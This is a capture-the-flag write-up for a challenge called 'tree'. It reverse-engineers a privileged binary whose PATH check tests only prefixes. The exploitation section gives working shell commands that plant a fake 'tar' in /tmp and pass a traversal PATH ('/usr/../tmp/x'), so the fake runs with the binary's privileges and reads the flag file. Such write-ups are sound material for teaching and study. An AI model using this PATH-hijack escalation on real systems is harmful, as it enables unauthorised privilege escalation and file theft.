# `tree` — CTF Writeup

**Category:** Reverse Engineering / Privilege Escalation
**Flag:** `Securinets{tr33_w4lk3d_1nt0_y0ur_P4TH}`

> Co-solved with a teammate.

---

## Overview

A restricted shell (`nc 48.220.32.75 1337`) lets us run a custom `tree` binary. Besides
printing directories, it has a `-z <name>` option that archives a directory as root-owned
`tree` via `tar`. The flag is at `/flag.txt`, mode `0400`, owned by `tree`.

The bug: the "safe PATH" check validates `PATH` by a naive prefix `strncmp`. A traversal
component like `/usr/../tmp/x` *passes* the prefix test but *resolves* elsewhere. Since
the `-z` path raises privileges to `tree` before `execvp("tar", …)`, a planted fake `tar`
runs as `tree` and reads the flag.

---

## Reversing

**Privilege model (`main`).** The binary records both real and effective ids, then
`seteuid`s down to the calling user for the normal listing (`sub_13D2`) — unprivileged.
Only when `-z` is given does it raise back:

```c
if (v14 != nullptr) {
    seteuid(v11); setegid(v13);   // RAISE euid/egid back to tree
    v8 |= sub_16FB(s, v14);       // privileged archive path
}
```

**Archive sink (`sub_16FB`).**

```c
s = getenv("PATH");
if (s && sub_157E(s)) {                   // (A) PATH "safety" check
    if (sub_1662(a2)) {                   // (B) name: 1..32 of [A-Za-z0-9_-]
        value = strdup(s);
        pid = fork();
        if (pid == 0) {
            ruid = geteuid();             // = tree
            setresgid(...); setresuid(ruid,ruid,ruid);  // FULL switch to tree
            clearenv();
            setenv("PATH", value, 1);     // (C) restores OUR PATH
            file = {"tar","-czf",v13,"-C",a1,".",NULL};
            execvp("tar", file);          // (D) resolves "tar" via OUR PATH
```

`setresuid(geteuid(),…)` fully becomes `tree`, and `execvp` looks up `tar` by name in the
PATH we control — so we pick which `tar` runs as `tree`.

**The vulnerable check (`sub_157E`).** Each `:`-separated component is accepted only if it
starts with `/usr/`, equals `/bin`, or starts with `/bin/`. It's a pure textual **prefix**
test — no canonicalization. So `/usr/../tmp/x` passes (prefix `/usr/`) yet resolves to
`/tmp/x`, an attacker-writable directory.

---

## Exploitation

```sh
mkdir -p /tmp/x
printf '#!/bin/sh\n/bin/cat /flag.txt\n' > /tmp/x/tar
chmod 755 /tmp/x /tmp/x/tar
PATH=/usr/../tmp/x $(command -v tree) -z pwn /
```

`PATH=/usr/../tmp/x` passes the prefix check but resolves to `/tmp/x`; `-z pwn` triggers
the privileged branch; the child becomes `tree`, restores our PATH, and `execvp("tar")`
runs `/tmp/x/tar` — our script — as `tree`, which owns the `0400` flag.

```
Securinets{tr33_w4lk3d_1nt0_y0ur_P4TH}
archived to /srv/tree/archives/40000-pwn.tar.gz
```

---

## TL;DR

`sub_157E` validated `PATH` with a prefix `strncmp(s, "/usr/", 5)`, which `/usr/../tmp/x`
passes while resolving elsewhere — so we controlled where the privileged
`execvp("tar", …)` found its `tar`. The `-z` path `setresuid`'d fully to `tree`, so our
fake `tar` ran as `tree`, owner of the `0400` `/flag.txt`.
